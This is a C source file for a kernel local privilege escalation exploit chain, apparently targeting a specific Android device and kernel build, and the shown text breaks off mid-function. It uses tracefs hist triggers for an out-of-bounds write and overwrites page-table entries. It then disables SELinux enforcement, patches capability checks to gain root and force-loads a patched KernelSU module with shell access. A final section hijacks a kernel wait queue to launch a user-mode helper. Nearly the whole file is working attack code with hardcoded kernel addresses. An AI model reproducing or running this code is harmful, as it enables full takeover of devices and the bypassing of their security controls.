/* fast769c.c - CVE-2026-769c fastest complete chain (millisecond-scale LPE
 * + KernelSU load on PYB110 / 6.18.21).
 *
 * Design (see docs/FAST_CHAIN.zh.md):
 *  - one synthetic event `ev long[] st; char[] s` serves as both the A1
 *    read-side neighbour oracle and the P1 128B OOB write;
 *  - one hist trigger with constant-typed expressions (size*0+CONST, type
 *    "long") is installed once and re-triggered by ordinary write faults
 *    (no size filter, no re-arm, no hist rewrite);
 *  - oracle geometry T=4044 (marker cnt=4018, event 4044B): st copies 8B
 *    past the 28B event, s prints the physical neighbour page offset 0;
 *  - rotation rule: HIT probe(0) -> one extra completed probe(0) -> ring-list
 *    index 1 is the validated page;
 *  - write geometry T=4048 (marker cnt=4022, event 4048B): 128B copy at ring
 *    4076 = 4B page tail + 124B neighbour page = PTE[0..14] + PTE[15] low32;
 *    payload V[0]=PA_S, V[1]=PA_K, V[2]=PA_S, V[3..14]=PTE_zero, V[15]=0;
 *  - hit region found without faults: page 0 was read-faulted during spray
 *    (PTE_zero); V[0]=PA_S makes selinux_state word (0x01010101) visible at
 *    region+0x630; scan from a CPU that never touched that range (no stale
 *    TLB);
 *  - escalation via static_call keys (capable/capset) + enforcing=0 +
 *    capset(full)+setresuid(0), keys restored immediately;
 *  - gate: in-process patch of manager_raw.ko (240 SHN_UNDEF symbols ->
 *    SHN_ABS link+slide; vermagic already exact) + init_module(allow_shell=1);
 *  - repair round restores PTE[0..14]=PTE_zero on the same validated page;
 *  - cleanup (root) runs in a child in parallel with the gate: enable-file
 *    SOFT_DISABLED writes, hist O_TRUNC unreg (1 sync), two enable_event
 *    removals, synth delete, buffer restore, trace reset, error_log truncate.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define TR          "/sys/kernel/tracing"
#define TRIG        TR "/events/kmem/rss_stat/trigger"
#define SYNTH       TR "/synthetic_events"
#define TRACE       TR "/trace"
#define TRACING_ON  TR "/tracing_on"
#define UHID        "/dev/uhid"
#define GATE_DIR    "/data/local/tmp/ksu_gate"
#define GATE_MODULE GATE_DIR "/kg5_kernelsu_223.ko"

#define TCPU        7
#define SPRAY_N     2048
#define SPRAY_B     64
#define GROW_KB     11
#define ORACLE_T    4044
#define WRITE_T     4048
#define MAXP        32

#define PA_BASE     0xc7800000ULL
#define OFF_PA_K    0x2991000ULL
#define OFF_PA_S    0x299a000ULL
#define OFF_PA_Z    0x2942000ULL
#define PTE_FLAGS_N 0x00e8000000000f43ULL
#define PTE_ZERO_FLAGS 0x0160000000000fc3ULL
#define LK_CAP_CAPABLE       0xffffffc080227b6cULL
#define LK_SAFESETID_CAPABLE 0xffffffc08024e554ULL
#define LK_SELINUX_CAPABLE   0xffffffc0800b4964ULL
#define LK_BPF_LSM_CAPABLE   0xffffffc08024d94cULL
#define LK_CAP_CAPSET        0xffffffc08031c5e4ULL
#define LK_SELINUX_CAPSET    0xffffffc080934150ULL
#define LK_BPF_LSM_CAPSET    0xffffffc0806993b0ULL
#define SLIDE_MIN 0xf8fe00000ULL
#define SLIDE_MAX 0x2eafa00000ULL
#define SLIDE_ALIGN 0x200000ULL

#define SHN_ABS 0xFFF1
#ifndef __NR_init_module
#define __NR_init_module 105
#endif
#ifndef SYS_capset
#define SYS_capset 91
#endif

#include "ksu_syms_link_kg5_223.inc"

static int g_fail = 0;
static int g_pid = 0;
static uint8_t *g_pool = NULL;
static size_t g_pool_off = 0, g_pool_sz = 0;
static char g_mbuf[4096];
static int g_marker_fd = -1, g_on_fd = -1, g_stats_fd = -1;
static int g_uhid_fd = -1;
static uint64_t g_obj = 0, g_input_buf = 0;
static int g_orig_buf_kb = 1410;
static int g_kmalloc_was = 0;
static char g_stats_path[128];

/* keeper */
static int g_keeper_sock = -1;
static pid_t g_keeper_pid = -1;

/* spray mappings */
static uint8_t *g_sbase[MAXP];
static int g_scnt[MAXP];
static int g_scpu[MAXP];
static int g_sn = 0;

static long long g_t0 = 0;
static long long now_us(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000000 + ts.tv_nsec / 1000;
}
static void logmsg(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    fprintf(stdout, "F769C +%lldus: ", g_t0 ? now_us() - g_t0 : 0);
    vfprintf(stdout, fmt, ap);
    fputc('\n', stdout);
    fflush(stdout);
    va_end(ap);
}
static void check(int cond, const char *name) {
    if (cond) logmsg("CHECK PASS %s", name);
    else { logmsg("CHECK FAIL %s", name); g_fail++; }
}
static void tmark(const char *name) { logmsg("TIMING %s", name); }

static int write_append(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd < 0) return -1;
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { errno = e; return -1; }
    return 0;
}
static int write_plain(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) return -1;
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { errno = e; return -1; }
    return 0;
}
static int read_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, sz - 1);
    int e = errno; close(fd);
    if (n < 0) { errno = e; return -1; }
    buf[n] = 0;
    return (int)n;
}
static int pin_cpu(int cpu) {
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}
static void reset_trace_all(void) {
    int fd = open(TRACE, O_WRONLY | O_TRUNC);
    if (fd >= 0) close(fd);
}
static char g_cpu_trace[128];
static void reset_cpu7(void) {
    int fd = open(g_cpu_trace, O_WRONLY | O_TRUNC);
    if (fd >= 0) close(fd);
}
static void ts(int on) {
    char c = on ? '1' : '0';
    (void)pwrite(g_on_fd, &c, 1, 0);
}
static int stats(long *e, long *b) {
    char buf[512];
    ssize_t n = pread(g_stats_fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0) return -1;
    buf[n] = 0;
    char *p = strstr(buf, "entries:"); *e = p ? strtol(p + 8, NULL, 10) : -1;
    p = strstr(buf, "bytes:"); *b = p ? strtol(p + 6, NULL, 10) : -1;
    return (*e >= 0 && *b >= 0) ? 0 : -1;
}
static int fault_page(void) {
    if (!g_pool || g_pool_off + 4096 > g_pool_sz) return -1;
    volatile uint8_t *p = g_pool + g_pool_off;
    g_pool_off += 4096;
    *p = 0x5a;
    return 0;
}
static void __attribute__((noinline)) touch_stack(int depth) {
    volatile char buf[4096];
    buf[0] = (char)depth; buf[4095] = (char)depth;
    if (depth > 0) touch_stack(depth - 1);
}
static int pad_big(int T) {
    int cnt = T - 26; /* large event: len = ALIGN(cnt+26,4) = T */
    ssize_t n = write(g_marker_fd, g_mbuf, (size_t)cnt);
    if (n != cnt) { logmsg("pad_big T=%d cnt=%d rc=%zd errno=%d", T, cnt, n, errno); return -1; }
    return 0;
}

/* ---------------- keeper ---------------- */
static void keeper_child(int sock) {
    int nf = open("/dev/null", O_RDWR);
    if (nf >= 0) { dup2(nf, 0); dup2(nf, 1); dup2(nf, 2); if (nf > 2) close(nf); }
    sigset_t set; sigfillset(&set); sigprocmask(SIG_BLOCK, &set, NULL);
    prctl(PR_SET_NAME, "769c-keeper", 0, 0, 0);
    for (;;) {
        char cbuf[CMSG_SPACE(sizeof(int))];
        char b[8];
        struct iovec iov = { .iov_base = b, .iov_len = sizeof(b) };
        struct msghdr msg; memset(&msg, 0, sizeof(msg));
        msg.msg_iov = &iov; msg.msg_iovlen = 1;
        msg.msg_control = cbuf; msg.msg_controllen = sizeof(cbuf);
        ssize_t n = recvmsg(sock, &msg, 0);
        if (n <= 0) { pause(); continue; }
        if (b[0] == 'q') _exit(0);
    }
}
static void keeper_start(void) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, sv) != 0) return;
    pid_t p = fork();
    if (p < 0) { close(sv[0]); close(sv[1]); return; }
    if (p == 0) { close(sv[0]); setsid(); keeper_child(sv[1]); _exit(0); }
    close(sv[1]);
    g_keeper_sock = sv[0]; g_keeper_pid = p;
    logmsg("keeper: started pid=%d", (int)p);
}
static int keeper_hold_fd(int fd) {
    if (g_keeper_sock < 0 || fd < 0) return -1;
    char b = 'f';
    struct iovec iov = { .iov_base = &b, .iov_len = 1 };
    char cbuf[CMSG_SPACE(sizeof(int))]; memset(cbuf, 0, sizeof(cbuf));
    struct msghdr msg; memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov; msg.msg_iovlen = 1;
    msg.msg_control = cbuf; msg.msg_controllen = sizeof(cbuf);
    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_SOCKET; cm->cmsg_type = SCM_RIGHTS; cm->cmsg_len = CMSG_LEN(sizeof(int));
    memcpy(CMSG_DATA(cm), &fd, sizeof(int));
    ssize_t n = sendmsg(g_keeper_sock, &msg, 0);
    logmsg("keeper: hold fd=%d rc=%zd", fd, n);
    return n == 1 ? 0 : -1;
}
static void keeper_release(void) {
    if (g_keeper_sock >= 0) {
        char q = 'q';
        ssize_t sr = send(g_keeper_sock, &q, 1, 0);
        logmsg("keeper: release send_rc=%zd", sr);
        close(g_keeper_sock); g_keeper_sock = -1;
    }
    if (g_keeper_pid > 0) {
        int st = 0;
        for (int i = 0; i < 100; i++) {
            pid_t w = waitpid(g_keeper_pid, &st, WNOHANG);
            if (w == g_keeper_pid || w < 0) break;
            usleep(1000);
        }
        g_keeper_pid = -1;
    }
}
static void pause_retain(const char *why) {
    sigset_t set; sigfillset(&set); sigprocmask(SIG_BLOCK, &set, NULL);
    logmsg("PAUSE_RETAIN %s (parking)", why);
    for (;;) pause();
}

/* ---------------- spray threads ---------------- */
struct sp_arg { int cpu; int n; int idx; };
static void *spray_thread(void *p) {
    struct sp_arg *a = p;
    cpu_set_t s; CPU_ZERO(&s); CPU_SET(a->cpu, &s);
    sched_setaffinity(0, sizeof(s), &s);
    size_t len = (size_t)a->n * (2u << 20) + (2u << 20);
    uint8_t *raw = mmap(NULL, len, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (raw == MAP_FAILED) return NULL;
    uintptr_t base = ((uintptr_t)raw + (2u << 20) - 1) & ~(uintptr_t)((2u << 20) - 1);
    for (int i = 0; i < a->n; i++) {
        volatile uint8_t *q = (volatile uint8_t *)(base + (uintptr_t)i * (2u << 20));
        (void)*q;
    }
    g_sbase[a->idx] = (uint8_t *)base;
    g_scnt[a->idx] = a->n;
    g_scpu[a->idx] = a->cpu;
    return (void *)base;
}
static int spray_all_parallel(int n, int cpus_mask) {
    pthread_t th[8]; struct sp_arg args[8]; int nt = 0;
    g_sn = 0;
    for (int c = 0; c < 8; c++) {
        if (!(cpus_mask & (1 << c))) continue;
        args[nt].cpu = c; args[nt].n = n; args[nt].idx = g_sn++;
        if (pthread_create(&th[nt], NULL, spray_thread, &args[nt]) != 0) return -1;
        nt++;
    }
    for (int i = 0; i < nt; i++) pthread_join(th[i], NULL);
    for (int i = 0; i < g_sn; i++) if (!g_sbase[i]) return -1;
    return 0;
}
static int spray_one_cpu(int cpu, int n) {
    if (g_sn >= MAXP) return -1;
    struct sp_arg a = { .cpu = cpu, .n = n, .idx = g_sn };
    if (!spray_thread(&a)) return -1;
    g_sn++;
    return 0;
}

/* ---------------- leak ---------------- */
static uint64_t parse_kmalloc(const uint8_t *raw, size_t len) {
    size_t off = 16; uint64_t found = 0;
    while (off + 4 <= len) {
        uint32_t hdr; memcpy(&hdr, raw + off, 4);
        unsigned tl = hdr & 0x1f, td = hdr >> 5;
        size_t evlen = 0, doff = 0;
        if (tl == 0) { if (off + 8 > len) break; uint32_t dl; memcpy(&dl, raw + off + 4, 4); evlen = (size_t)dl + 4; doff = 8; }
        else if (tl <= 28) { evlen = (size_t)tl * 4 + 4; doff = 4; }
        else if (tl == 29) { if (td == 0) break; if (off + 8 > len) break; uint32_t dl; memcpy(&dl, raw + off + 4, 4); evlen = (size_t)dl + 4; off += evlen; continue; }
        else if (tl == 30) { if (off + 4 > len) break; off += 4; continue; }
        else if (tl == 31) { if (off + 8 > len) break; off += 8; continue; }
        else break;
        if (evlen < 8 || evlen > len - off) break;
        const uint8_t *p = raw + off + doff; size_t plen = evlen - doff;
        if (plen >= 40) {
            uint64_t ptr, req, alloc;
            memcpy(&ptr, p + 16, 8); memcpy(&req, p + 24, 8); memcpy(&alloc, p + 32, 8);
            if (req == 9232 && alloc == 16384 && (ptr >> 48) == 0xffff) found = ptr;
        }
        off += evlen;
    }
    return found;
}

/* ---------------- oracle / round ---------------- */
static char g_tbuf[65536];
static int read_trace_pipe(void) {
    char path[128]; snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe", TCPU);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return -1;
    int total = 0;
    for (int i = 0; i < 8 && total < (int)sizeof(g_tbuf) - 1; i++) {
        ssize_t n = read(fd, g_tbuf + total, sizeof(g_tbuf) - 1 - total);
        if (n > 0) { total += (int)n; continue; }
        break;
    }
    close(fd); g_tbuf[total] = 0; return total;
}
static int parse_oracle(uint8_t *out, int outsz) {
    char *p = strstr(g_tbuf, "s=");
    if (!p) return -1;
    p += 2; int n = 0;
    while (*p && *p != '\n' && n < outsz) out[n++] = (uint8_t)*p++;
    return n;
}
static uint32_t g_sig = 0;
static int uhid_write_payload(const void *q, size_t n) {
    errno = 0;
    ssize_t wn = write(g_uhid_fd, q, n);
    if (wn == -1 && errno == EOPNOTSUPP) return 0;
    logmsg("uhid write rc=%zd errno=%d", wn, errno);
    return -1;
}
static int set_oracle_payload(void) {
    uint64_t oq[16]; memset(oq, 0, sizeof(oq));
    oq[0] = 0xdeadbeef00000000ULL | 0xffffffffULL;
    return uhid_write_payload(oq, 128);
}
/* returns 1 completed (trace_pipe read done, rotation happened), 0 stats
 * mismatch (no rotation), -1 error. *is_sig set on completed probe. */
static int do_probe(int target, int *is_sig) {
    if (is_sig) *is_sig = 0;
    pin_cpu(TCPU);
    if (set_oracle_payload() != 0) return -1;
    reset_cpu7();
    ts(1);
    for (int p = 0; p < target; p++) if (pad_big(4080) != 0) { ts(0); return -1; }
    if (pad_big(ORACLE_T) != 0) { ts(0); return -1; }
    ts(0);
    long e, b;
    if (stats(&e, &b) != 0) return -1;
    long ee = target + 1, eb = 4080L * target + ORACLE_T;
    if (!(e == ee && b == eb)) return 0;
    ts(1);
    if (fault_page() != 0) { ts(0); return -1; }
    ts(0);
    long e2, b2;
    if (stats(&e2, &b2) != 0) return -1;
    if (!(e2 == ee + 1 && b2 == eb + 28)) return 0;
    int tn = read_trace_pipe();
    if (tn <= 0) return 0; /* no data read: treat as not completed */
    uint8_t ob[64]; int on = parse_oracle(ob, sizeof(ob));
    if (is_sig) *is_sig = (on == 4 && memcmp(ob, &g_sig, 4) == 0);
    return 1;
}
static int do_oracle_completed(int target, int *is_sig, int tries) {
    for (int i = 0; i < tries; i++) {
        int r = do_probe(target, is_sig);
        if (r == 1) return 1;
        if (r < 0) return -1;
    }
    return 0;
}
static void pack_ptes(const uint64_t V[16], uint64_t q[16]) {
    q[0] = 0xffffffffULL | ((V[0] & 0xffffffffULL) << 32);
    for (int k = 1; k <= 14; k++)
        q[k] = ((V[k-1] >> 32) & 0xffffffffULL) | ((V[k] & 0xffffffffULL) << 32);
    q[15] = ((V[14] >> 32) & 0xffffffffULL);
}
/* OOB write round at ring-list index target (1).  returns 0 exact (+1/+28),
 * 1 no event (post==pre), 2 ambiguous, -1 pre mismatch/error. */
static int do_round(int target, const uint64_t q[16]) {
    pin_cpu(TCPU);
    if (uhid_write_payload(q, 128) != 0) return -1;
    reset_cpu7();
    ts(1);
    for (int p = 0; p < target; p++) if (pad_big(4080) != 0) { ts(0); return -1; }
    if (pad_big(WRITE_T) != 0) { ts(0); return -1; }
    ts(0);
    long e, b;
    if (stats(&e, &b) != 0) return -1;
    long ee = target + 1, eb = 4080L * target + WRITE_T;
    if (!(e == ee && b == eb)) return -1;
    ts(1);
    if (fault_page() != 0) { ts(0); return -1; }
    ts(0);
    long e2, b2;
    if (stats(&e2, &b2) != 0) return -1;
    if (e2 == ee + 1 && b2 == eb + 28) return 0;
    if (e2 == ee && b2 == eb) return 1;
    return 2;
}

/* ---------------- cleanup (root child) ---------------- */
static void cleanup_tracefs(int orig_kb) {
    {
        char eb[16];
        if (read_file("/sys/fs/selinux/enforce", eb, sizeof(eb)) > 0 && atoi(eb) != 0) {
            int fd = open("/sys/fs/selinux/enforce", O_WRONLY);
            if (fd >= 0) { (void)write(fd, "0", 1); close(fd); }
            logmsg("cleanup: enforce was %s, wrote 0", eb);
        }
    }
    /* 1. remove hist via O_TRUNC (unreg_all: one sync) */
    { int fd = open(TRIG, O_WRONLY | O_TRUNC); if (fd >= 0) close(fd); }
    /* 2. remove enable_event triggers (sm_ref -> 0) */
    int re1 = write_append(TRIG, "!enable_event:synthetic:ev");
    int re2 = write_append(TRIG, "!enable_event:kmem:kmalloc");
    /* 3. with sm_ref == 0 no trigger can re-enable the target events any more,
     *    so writing "0" to their enable file unregisters them if the trigger
     *    removal left them ENABLED (SOFT_DISABLED had been cleared by a
     *    background rss_stat event during the window above).  Race-free. */
    int ed = (write_plain(TR "/events/synthetic/ev/enable", "0") == 0);
    int kd = (write_plain(TR "/events/kmem/kmalloc/enable", "0") == 0);
    /* 4. delete synth event (dance fallback if still ENABLED, e.g. as shell) */
    errno = 0;
    if (write_append(SYNTH, "!ev") != 0) {
        int e = errno;
        logmsg("cleanup: !ev failed errno=%d (re1=%d ed=%d), disable_event dance", e, re1, ed);
        (void)write_append(TRIG, "disable_event:synthetic:ev");
        fault_page();
        (void)write_append(TRIG, "!disable_event:synthetic:ev");
        (void)write_append(SYNTH, "!ev");
    }
    /* 5. kmalloc event must be disabled again */
    {
        char eb[16];
        if (read_file(TR "/events/kmem/kmalloc/enable", eb, sizeof(eb)) > 0 && atoi(eb) != 0) {
            logmsg("cleanup: kmalloc still enabled (re2=%d kd=%d), disable_event dance", re2, kd);
            (void)write_append(TRIG, "disable_event:kmem:kmalloc");
            fault_page();
            (void)write_append(TRIG, "!disable_event:kmem:kmalloc");
        }
    }
    /* 5b. restore kmalloc enable if it was on before the chain */
    if (g_kmalloc_was) (void)write_plain(TR "/events/kmem/kmalloc/enable", "1");
    /* 6. restore ring size + reset + error_log */
    char b[32]; snprintf(b, sizeof(b), "%d", orig_kb);
    (void)write_plain(TR "/buffer_size_kb", b);
    reset_trace_all();
    { int fd = open(TR "/error_log", O_WRONLY | O_TRUNC); if (fd >= 0) close(fd); }
}

/* ---------------- in-process ko patch + init_module ---------------- */
static uint16_t rd16(const uint8_t *p) { return (uint16_t)(p[0] | (p[1] << 8)); }
static uint32_t rd32(const uint8_t *p) { return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24); }
static uint64_t rd64(const uint8_t *p) { return (uint64_t)rd32(p) | ((uint64_t)rd32(p + 4) << 32); }
static void wr16(uint8_t *p, uint16_t v) { p[0] = (uint8_t)v; p[1] = (uint8_t)(v >> 8); }
static void wr64(uint8_t *p, uint64_t v) { for (int i = 0; i < 8; i++) p[i] = (uint8_t)(v >> (8 * i)); }

static const char *sym_link_lookup(const char *name, uint64_t *link) {
    for (int i = 0; i < KG_SYMS_LINK_N; i++) {
        if (strcmp(kg_syms_link[i].name, name) == 0) { *link = kg_syms_link[i].link; return kg_syms_link[i].name; }
    }
    return NULL;
}
static int patch_module_syms(uint8_t *data, size_t len, uint64_t slide, int *patched) {
    *patched = 0;
    if (len < 64 || memcmp(data, "\x7f""ELF", 4) != 0) return -1;
    uint64_t shoff = rd64(data + 0x28);
    uint16_t shentsize = rd16(data + 0x3a), shnum = rd16(data + 0x3c);
    if (shentsize != 64 || shoff + (uint64_t)shnum * 64 > len) return -2;
    int sym_i = -1;
    for (int i = 0; i < shnum; i++) {
        const uint8_t *s = data + shoff + (size_t)i * 64;
        if (rd32(s + 4) == 2) { sym_i = i; break; } /* SHT_SYMTAB */
    }
    if (sym_i < 0) return -3;
    const uint8_t *ss = data + shoff + (size_t)sym_i * 64;
    uint64_t sym_off = rd64(ss + 0x18), sym_sz = rd64(ss + 0x20);
    uint32_t link = rd32(ss + 0x28);
    if (link >= shnum || sym_off + sym_sz > len) return -4;
    const uint8_t *ls = data + shoff + (size_t)link * 64;
    uint64_t str_off = rd64(ls + 0x18), str_sz = rd64(ls + 0x20);
    if (str_off + str_sz > len) return -5;
    for (uint64_t o = 0; o + 24 <= sym_sz; o += 24) {
        uint8_t *se = data + sym_off + o;
        uint32_t nameoff = rd32(se);
        uint16_t shndx = rd16(se + 6);
        if (shndx != 0 || nameoff == 0 || nameoff >= str_sz) continue;
        const char *name = (const char *)(data + str_off + nameoff);
        size_t nl = strnlen(name, (size_t)(str_sz - nameoff));
        if (nl == 0 || nl >= str_sz - nameoff) continue;
        uint64_t linkv = 0;
        if (!sym_link_lookup(name, &linkv)) continue;
        wr16(se + 6, SHN_ABS);
        wr64(se + 8, linkv + slide);
        (*patched)++;
    }
    return 0;
}
/* Append/replace vermagic in .modinfo exactly like ko_patch's patch_vermagic:
 * rename existing "vermagic=" to "zermagic=", append "vermagic=<magic>\0" at
 * EOF and update the .modinfo section header. */
static int patch_vermagic(uint8_t **pdata, size_t *plen, const char *magic) {
    uint8_t *data = *pdata; size_t len = *plen;
    if (len < 64 || memcmp(data, "\x7f""ELF", 4) != 0) return -1;
    uint64_t shoff = rd64(data + 0x28);
    uint16_t shentsize = rd16(data + 0x3a), shnum = rd16(data + 0x3c), shstrndx = rd16(data + 0x3e);
    if (shentsize != 64 || shoff + (uint64_t)shnum * 64 > len || shstrndx >= shnum) return -2;
    const uint8_t *shs = data + shoff + (size_t)shstrndx * 64;
    uint64_t str_off = rd64(shs + 0x18), str_sz = rd64(shs + 0x20);
    if (str_off + str_sz > len) return -3;
    int idx = -1;
    for (int i = 0; i < shnum; i++) {
        const uint8_t *sh = data + shoff + (size_t)i * 64;
        uint32_t no = rd32(sh);
        if (no >= str_sz) continue;
        const char *nm = (const char *)(data + str_off + no);
        if (strncmp(nm, ".modinfo", 8) == 0 && (nm[8] == 0 || nm[8] == '.')) { idx = i; break; }
    }
    if (idx < 0) return -4;
    uint8_t *mh = data + shoff + (size_t)idx * 64;
    uint64_t old_off = rd64(mh + 0x18), old_sz = rd64(mh + 0x20);
    if (old_off + old_sz > len) return -5;
    size_t magic_len = strlen(magic);
    size_t new_sz = (size_t)old_sz + 10 + magic_len;
    uint8_t *blob = malloc(new_sz);
    if (!blob) return -6;
    memcpy(blob, data + old_off, (size_t)old_sz);
    for (size_t i = 0; i + 9 <= (size_t)old_sz; i++)
        if (memcmp(blob + i, "vermagic=", 9) == 0) memcpy(blob + i, "zermagic=", 9);
    memcpy(blob + old_sz, "vermagic=", 9);
    memcpy(blob + old_sz + 9, magic, magic_len);
    blob[old_sz + 9 + magic_len] = 0;
    uint8_t *grown = realloc(data, len + new_sz);
    if (!grown) { free(blob); return -7; }
    data = grown;
    memcpy(data + len, blob, new_sz);
    free(blob);
    mh = data + shoff + (size_t)idx * 64;
    wr64(mh + 0x18, len);
    wr64(mh + 0x20, new_sz);
    *pdata = data; *plen = len + new_sz;
    return 0;
}
static int module_live(void) {
    char *b = NULL; size_t n = 0;
    int fd = open("/proc/modules", O_RDONLY);
    if (fd < 0) return 0;
    b = malloc(1 << 18);
    if (!b) { close(fd); return 0; }
    n = (size_t)read(fd, b, (1 << 18) - 1);
    close(fd);
    if ((ssize_t)n <= 0) { free(b); return 0; }
    b[n] = 0;
    int live = 0;
    char *p = b;
    while ((p = strstr(p, "kernelsu ")) != NULL) {
        char *e = strchr(p, '\n');
        if (!e) e = b + n;
        {
            int found = 0;
            for (char *z = p; z + 5 <= e; z++) if (memcmp(z, " Live", 5) == 0) { found = 1; break; }
            if (found) { live = 1; break; }
        }
        p = e;
    }
    free(b);
    return live;
}
static int gate_load_kernelsu(uint64_t slide) {
    char path[256]; snprintf(path, sizeof(path), "%s", GATE_MODULE);
    int fd = open(path, O_RDONLY);
    if (fd < 0) { logmsg("GATE open %s errno=%d", path, errno); return -1; }
    struct stat st;
    if (fstat(fd, &st) != 0) { close(fd); return -1; }
    size_t len = (size_t)st.st_size;
    uint8_t *img = malloc(len);
    if (!img) { close(fd); return -1; }
    ssize_t rn = read(fd, img, len);
    close(fd);
    if (rn != (ssize_t)len) { free(img); return -1; }
    int patched = 0;
    int pr = patch_module_syms(img, len, slide, &patched);
    logmsg("GATE patch rc=%d patched=%d (expect %d)", pr, patched, KG_SYMS_LINK_N);
    if (pr != 0 || patched != KG_SYMS_LINK_N) { free(img); return -1; }
    {
        char rel[128] = {0};
        char rb[256];
        if (read_file("/proc/sys/kernel/osrelease", rb, sizeof(rb)) > 0) {
            size_t l = 0; while (rb[l] && rb[l] != '\n' && l + 1 < sizeof(rel)) { rel[l] = rb[l]; l++; }
            rel[l] = 0;
        }
        char magic[256];
        snprintf(magic, sizeof(magic), "%s SMP preempt mod_unload modversions aarch64", rel);
        int vr = patch_vermagic(&img, &len, magic);
        logmsg("GATE vermagic rc=%d magic=[%s] newlen=%zu", vr, magic, len);
        if (vr != 0) { free(img); return -1; }
    }
    errno = 0;
    long rc = syscall(__NR_init_module, img, (unsigned long)len, "allow_shell=1");
    int e = errno;
    logmsg("GATE init_module rc=%ld errno=%d (%s)", rc, e, strerror(e));
    free(img);
    int live = module_live();
    logmsg("GATE kernelsu_live=%d", live);
    if (rc == 0 && live) return 0;
    if (rc == -1 && e == EEXIST && live) { logmsg("GATE kernelsu already live (EEXIST accepted)"); return 0; }
    return -1;
}
/* ---------------- kernel-domain UMH trigger (uhid report_wait hijack) ----------------
 * Same layout as ksu_umh.inc (validated on 6.18.21) but the uhid pages are
 * already mapped by the OOB payload at PTE[3..5] (pg0=obj, pg1=obj+0x1000,
 * pg2=obj+0x2000), so no self-map is needed.  The fake subprocess_info lives
 * in the uhid kmalloc-16k slack (obj+0x2500); env2 carries KSU_SLIDE. */
#define UMH_OFF_RUNNING      0x28ULL
#define UMH_OFF_REPORT_WAIT  0x12b0ULL
#define UMH_P1_REPORT_RUN    0x2c8
#define UMH_P1_REPORT_ID     0x2cc
#define UMH_P1_REPORT_TYPE   0x2d0
#define UMH_EV_GET_REPORT_REPLY 10U
#define UMH_LINK_AIO_POLL_WAKE 0xffffffc08079f998ULL
#define UMH_LINK_UMH_EXEC_WORK 0xffffffc0804deb24ULL
#define UMH_FAKE_BASE        0x2500ULL
static void umh_put64(uint8_t *p, size_t off, uint64_t v) { memcpy(p + off, &v, 8); }
static void umh_put32(uint8_t *p, size_t off, uint32_t v) { memcpy(p + off, &v, 4); }
static inline void umh_dsb(void) { __asm__ __volatile__("dsb ish" ::: "memory"); }
static inline void umh_isb(void) { __asm__ __volatile__("isb" ::: "memory"); }
static int umh_trigger_direct(uint8_t *pg0, uint8_t *pg1, uint8_t *pg2, uint64_t obj,
                              uint64_t slide, const char *helper_path,
                              const char *marker_path) {
    if ((obj >> 48) != 0xffff || (obj & 0x3fffULL) != 0) return -1;
    if (strlen(helper_path) + 1 > 0x60 || strlen(marker_path) + 1 > 0x40) return -1;
    uint64_t base_va = obj + UMH_FAKE_BASE;
    uint64_t head_va = obj + UMH_OFF_REPORT_WAIT + 8ULL;
    uint64_t hn = 0, hp = 0;
    memcpy(&hn, pg1 + 0x2b8, 8); memcpy(&hp, pg1 + 0x2c0, 8);
    logmsg("UMH report_wait.head=0x%llx/0x%llx (expect 0x%llx) running=%u",
           (unsigned long long)hn, (unsigned long long)hp, (unsigned long long)head_va, (unsigned)pg0[UMH_OFF_RUNNING]);
    if (hn != head_va || hp != head_va) return -1;
    memset(pg2 + 0x410, 0, 0xa00 - 0x410);
    uint8_t *b = pg2 + (UMH_FAKE_BASE - 0x2000ULL);
    umh_put64(b, 0x10, UMH_LINK_AIO_POLL_WAKE + slide);
    umh_put64(b, 0x18, head_va);
    umh_put64(b, 0x20, head_va);
    umh_put64(b, 0x30, base_va + 0x30);
    umh_put64(b, 0x38, base_va + 0x30);
    umh_put64(b, 0x40, UMH_LINK_UMH_EXEC_WORK + slide);
    umh_put64(b, 0x48, base_va + 0x100);
    umh_put64(b, 0x50, base_va + 0x180);
    umh_put64(b, 0x58, base_va + 0x200);
    umh_put64(b, 0x60, base_va + 0x220);
    umh_put32(b, 0x68, 0);
    umh_put64(b, 0x110, base_va + 0x110);
    umh_put64(b, 0x118, base_va + 0x110);
    strcpy((char *)b + 0x180, helper_path);
    strcpy((char *)b + 0x260, "PATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/data/adb/ksu/bin");
    snprintf((char *)b + 0x2e0, 0x60, "KSU_SLIDE=0x%llx", (unsigned long long)slide);
    strcpy((char *)b + 0x340, marker_path);
    umh_put64(b, 0x200, base_va + 0x180);
    umh_put64(b, 0x208, base_va + 0x340);
    umh_put64(b, 0x210, 0);
    umh_put64(b, 0x220, base_va + 0x260);
    umh_put64(b, 0x228, base_va + 0x2e0);
    umh_put64(b, 0x230, 0);
    umh_put64(pg1, 0x2b8, base_va + 0x18);
